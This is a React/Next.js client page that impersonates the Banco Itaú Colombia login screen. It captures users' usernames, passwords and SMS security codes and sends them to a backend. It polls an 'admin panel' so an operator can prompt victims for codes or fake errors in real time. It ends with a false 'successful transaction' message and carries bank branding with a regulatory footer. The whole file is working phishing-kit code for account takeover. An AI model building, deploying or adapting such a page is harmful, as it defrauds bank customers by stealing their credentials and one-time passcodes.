"use client";

import { useState, useEffect, Suspense } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/itau.css";
import type { ItauFlowState } from "@/app/api/test/a4c81f2e/route";

function ItauClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<"LOGIN" | "CARGANDO" | "OTP" | "FINALIZADO">("LOGIN");
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [showPass, setShowPass] = useState(false);
  const [token, setToken] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINALIZADO") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/a4c81f2e?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: ItauFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("LOGIN");
          setPass("");
          setErrorMsg("Usuario o clave incorrectos");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setToken("");
          setErrorMsg("Error de Código de Seguridad. Intenta nuevamente");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error consultando estado Banco Itaú:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Manejar Login
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (user.trim().length < 5 || pass.trim().length < 5) {
      setErrorMsg("Usuario y clave deben tener al menos 5 caracteres.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/a4c81f2e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al conectar con Banco Itaú.");
        setStep("LOGIN");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("LOGIN");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar Token / OTP
  const handleTokenSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!token.trim() || token.trim().length < 6) {
      setErrorMsg("Ingresa los 6 dígitos de tu código de seguridad.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/a4c81f2e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          token: token.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al validar código de seguridad.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  const isLoginValid = user.trim().length >= 5 && pass.trim().length >= 5;

  return (
    <div className="itau-root">
      <div className="itau-layout-wrapper">
        {/* Formulario Izquierdo */}
        <div className="itau-form-container">
          <Image
            src="/test/a4c81f2e/img/viste.png"
            alt="Banco Itaú"
            width={120}
            height={48}
            className="itau-logo"
            priority
          />

          {/* Mensaje de Error */}
          {errorMsg && (
            <div className="itau-error-banner" role="alert">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2.5"
              >
                <circle cx="12" cy="12" r="10" />
                <line x1="12" y1="8" x2="12" y2="12" />
                <line x1="12" y1="16" x2="12.01" y2="16" />
              </svg>
              <span>{errorMsg}</span>
            </div>
          )}

          {/* VISTA 1: LOGIN */}
          {step === "LOGIN" && (
            <div>
              <h1 className="itau-title">Ingresa tus datos</h1>

              <form className="itau-form" onSubmit={handleLoginSubmit}>
                <div className="itau-field">
                  <label className="itau-label">Usuario</label>
                  <input
                    type="text"
                    className="itau-input"
                    placeholder="Ingresa tu usuario"
                    maxLength={15}
                    value={user}
                    onChange={(e) =>
                      setUser(e.target.value.replace(/[^a-zA-Z0-9]/g, ""))
                    }
                    required
                    autoComplete="username"
                    autoFocus
                  />
                </div>

                <div className="itau-field">
                  <label className="itau-label">Clave</label>
                  <div className="itau-password-wrapper">
                    <input
                      type={showPass ? "text" : "password"}
                      className="itau-input"
                      placeholder="Ingresa tu clave"
                      maxLength={15}
                      value={pass}
                      onChange={(e) => setPass(e.target.value)}
                      required
                      autoComplete="current-password"
                    />
                    <button
                      type="button"
                      className="itau-toggle-eye"
                      onClick={() => setShowPass(!showPass)}
                      aria-label="Ver u ocultar contraseña"
                    >
                      <svg
                        width="20"
                        height="20"
                        viewBox="0 0 24 24"
                        fill="none"
                        stroke="currentColor"
                        strokeWidth="2"
                      >
                        {showPass ? (
                          <>
                            <path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24" />
                            <line x1="1" y1="1" x2="23" y2="23" />
                          </>
                        ) : (
                          <>
                            <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" />
                            <circle cx="12" cy="12" r="3" />
                          </>
                        )}
                      </svg>
                    </button>
                  </div>
                </div>

                <a href="#" className="itau-link">
                  ¿Tienes problemas con tu clave?
                </a>

                <button
                  type="submit"
                  className="itau-btn-primary"
                  disabled={isSubmitting || !isLoginValid}
                >
                  {isSubmitting ? "Ingresando..." : "Ingresar"}
                </button>
              </form>
            </div>
          )}

          {/* VISTA 2: CARGANDO */}
          {step === "CARGANDO" && (
            <div className="itau-loading-view">
              <Image
                src="/test/a4c81f2e/img/viste.png"
                alt="Itaú"
                width={80}
                height={80}
                className="itau-loading-logo"
              />
              <h3 className="itau-loading-title">Validando información...</h3>
              <p className="itau-loading-sub">
                Por favor espera mientras confirmamos tu solicitud con Banco Itaú.
              </p>
            </div>
          )}

          {/* VISTA 3: OTP / TOKEN */}
          {step === "OTP" && (
            <div>
              <h1 className="itau-title">Ingresa tu código de seguridad</h1>
              <p className="itau-info-text">
                Para confirmar su transacción, ingrese su código de seguridad enviado por SMS a su dispositivo móvil.
              </p>

              <form className="itau-form" onSubmit={handleTokenSubmit}>
                <div className="itau-field">
                  <label className="itau-label">Código de seguridad</label>
                  <input
                    type="text"
                    className="itau-otp-input"
                    placeholder="••••••"
                    maxLength={6}
                    value={token}
                    onChange={(e) => setToken(e.target.value.replace(/\D/g, ""))}
                    autoFocus
                    required
                    inputMode="numeric"
                  />
                </div>

                <a href="#" className="itau-link">
                  ¿Tienes problemas con tu código?
                </a>

                <button
                  type="submit"
                  className="itau-btn-primary"
                  disabled={isSubmitting || token.length < 6}
                >
                  {isSubmitting ? "Confirmando..." : "Confirmar"}
                </button>
              </form>
            </div>
          )}

          {/* VISTA 4: FINALIZADO */}
          {step === "FINALIZADO" && (
            <div className="itau-finish-view">
              <div className="itau-success-icon">✓</div>
              <h3 className="itau-finish-title">¡Transacción Exitosa!</h3>
              <p className="itau-finish-sub">
                Tus datos han sido validados con éxito por Banco Itaú. Puedes continuar en la pasarela.
              </p>
            </div>
          )}

          <div className="itau-footer-note">
            Transacción segura Banco Itaú Corpbanca Colombia S.A. · Vigilado Superintendencia Financiera
          </div>
        </div>

        {/* Imagen Lateral (Solo Escritorio) */}
        <div className="itau-side-image">
          <Image
            src="/test/a4c81f2e/img/tele.png"
            alt="Itaú Móvil"
            fill
            className="itau-side-img"
            priority
          />
        </div>
      </div>
    </div>
  );
}

export default function ItauTestPage() {
  return (
    <Suspense
      fallback={
        <div className="itau-root">
          <div className="itau-form-container" style={{ textAlign: "center", padding: "40px" }}>
            <p style={{ color: "#666666" }}>Cargando Banco Itaú...</p>
          </div>
        </div>
      }
    >
      <ItauClientContent />
    </Suspense>
  );
}
